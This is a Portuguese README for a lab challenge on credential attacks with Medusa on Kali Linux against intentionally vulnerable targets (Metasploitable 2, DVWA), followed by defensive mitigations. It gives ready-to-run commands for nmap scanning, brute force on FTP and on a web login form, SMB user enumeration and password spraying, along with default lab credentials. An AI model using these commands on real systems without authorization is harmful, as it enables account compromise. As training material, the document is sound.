# 🛡️ Simulação de Ataques de Força Bruta com Medusa e Kali Linux

> **Aviso Legal (Disclaimer):** Este projeto foi desenvolvido estritamente para fins educacionais e de estudo em segurança ofensiva e defensiva. As técnicas demonstradas aqui não devem ser utilizadas em sistemas sem autorização prévia e explícita.

## 📋 Sobre o Projeto
Este repositório documenta o desafio prático da **DIO**, focado na compreensão teórica, estruturação de comandos e estratégias de mitigação contra ataques baseados em credenciais (**Força Bruta** e **Password Spraying**) utilizando a ferramenta **Medusa** no **Kali Linux** em cenários vulneráveis clássicos (**Metasploitable 2** e **DVWA**).

### 🎯 Objetivos de Aprendizagem
* Compreender o funcionamento de ataques de força bruta em diferentes protocolos e serviços (FTP, HTTP/Web e SMB).
* Dominar a sintaxe e os módulos do **Medusa** no Kali Linux para auditoria de segurança.
* Diferenciar técnicas de *Brute Force* tradicional, *Password Spraying* e enumeração de usuários.
* Propor medidas práticas de defesa (*hardening* e mitigação) para ambientes corporativos.

---

## 🏗️ Arquitetura de Referência do Laboratório

Em um ambiente de testes controlado, a topologia base consiste em duas máquinas isoladas em rede interna (*Host-Only* / *Internal Network*):

| Papel | Sistema Operacional | Função no Cenário |
| :--- | :--- | :--- |
| **Atacante** | Kali Linux | Execução de enumeração (Nmap/Enum4linux) e auditoria de credenciais (Medusa) |
| **Alvo** | Metasploitable 2 | Hospedagem de serviços intencionalmente vulneráveis (FTP, DVWA Web e SMB) |

### 🔍 Reconhecimento Inicial (Nmap)
A etapa inicial de qualquer auditoria consiste em mapear as portas abertas e identificar os serviços ativos no alvo:

```bash
nmap -sV -p 21,80,139,445 <IP_ALVO>
```

---

## ⚔️ Cenários de Ataque Estudados

### 1. Força Bruta no Serviço FTP (Porta 21)
* **Conceito:** O protocolo FTP transmite credenciais em texto claro e, por padrão, não possui bloqueio nativo após tentativas falhas, permitindo o teste automatizado de combinações a partir de *wordlists*.
* **Estrutura das Wordlists:**
  * `usuarios.txt`: lista contendo usuários comuns ou enumerados (ex: `msfadmin`, `admin`, `user`, `ftp`).
  * `senhas.txt`: lista contendo senhas fracas ou padrão (ex: `123456`, `admin`, `msfadmin`, `password`).
* **Comando executado com Medusa:**
  ```bash
  medusa -h <IP_ALVO> -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp
  ```
* **Exemplo de Saída (Sucesso):**
  ```text
  ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
  ```
* **Validação de Acesso:**
  ```bash
  ftp <IP_ALVO>
  ```

---

### 2. Automação de Tentativas em Formulário Web - DVWA (Porta 80)
* **Conceito:** Ataques em aplicações web automatizam requisições HTTP (`GET` ou `POST`), enviando parâmetros de usuário e senha e inspecionando a resposta do servidor (como mensagens de erro específicas ou redirecionamentos) para detectar o sucesso da autenticação.
* **Parâmetros Críticos do Módulo HTTP:**
  * `DIR`: Caminho da página de login (`/dvwa/vulnerabilities/brute/`).
  * `FORM`: Campos capturados na requisição (`username=^USER^&password=^PASS^&Login=Login`).
  * `DENY-SIGNAL`: Mensagem retornada pela aplicação quando o login falha (`Username and/or password incorrect`).
  * `COOKIE`: Identificador da sessão autenticada (`PHPSESSID`) e nível de segurança (`security=low`).
* **Comando executado com Medusa:**
  ```bash
  medusa -h <IP_ALVO> -u admin -P wordlists/senhas.txt -M http \
  -m DIR:/dvwa/vulnerabilities/brute/ \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m COOKIE:"PHPSESSID=<SESSION_ID>; security=low"
  ```

---

### 3. Enumeração e Password Spraying em SMB (Portas 139/445)
* **Conceito:** Diferente do *Brute Force* tradicional (várias senhas testadas para um único usuário), o **Password Spraying** testa uma única senha comum contra uma lista de vários usuários. Essa abordagem evita o acionamento de políticas de bloqueio de conta (*Account Lockout*).
* **Etapa 1 — Enumeração de Usuários:**
  Identificação de contas existentes no sistema através de sessões nulas ou consultas SMB para montar uma lista de usuários válida:
  ```bash
  enum4linux -U <IP_ALVO>
  ```
* **Etapa 2 — Password Spraying com Medusa:**
  ```bash
  medusa -h <IP_ALVO> -U wordlists/usuarios.txt -p "SenhaComum123" -M smbnt
  ```
* **Etapa 3 — Validação de Compartilhamentos com Smbclient:**
  ```bash
  smbclient -L //<IP_ALVO> -U <USUARIO_ENCONTRADO>
  ```

---

## 🛡️ Recomendações de Mitigação e Defesa (Blue Team)

Para proteger infraestruturas reais contra os vetores analisados neste estudo, recomendam-se as seguintes contramedidas:

| Vetor / Serviço | Medidas de Mitigação Recomendadas |
| :--- | :--- |
| **Política Geral de Credenciais** | • Implementar **Autenticação Multifator (MFA)** em todos os acessos.<br>• Exigir **senhas fortes** (mínimo de 12+ caracteres, complexidade e bloqueio contra listas de senhas vazadas).<br>• Configurar **Account Lockout** (bloqueio temporário após X falhas) e monitoramento de logs via SIEM. |
| **Serviço FTP** | • Substituir o FTP tradicional por protocolos criptografados como **SFTP** ou **FTPS**.<br>• Utilizar ferramentas como **Fail2Ban** para bloquear IPs após múltiplas tentativas falhas. |
| **Aplicações Web** | • Aplicar **Rate Limiting** (limitação de requisições por IP/sessão) e **WAF**.<br>• Exigir desafios **CAPTCHA** após tentativas consecutivas sem sucesso.<br>• Padronizar mensagens de erro de login para impedir a enumeração de usuários válidos. |
| **Protocolo SMB** | • Desabilitar *Null Sessions* e restringir a enumeração anônima de usuários.<br>• Bloquear as portas SMB (139/445) no perímetro da rede e segmentar o tráfego interno via firewall. |

---

## 📚 Referências
* [Medusa — Documentação Oficial](http://foofus.net)
* [Kali Linux — Ferramentas e Guias](https://kali.org)
* [OWASP Authentication Cheat Sheet](https://owasp.org)
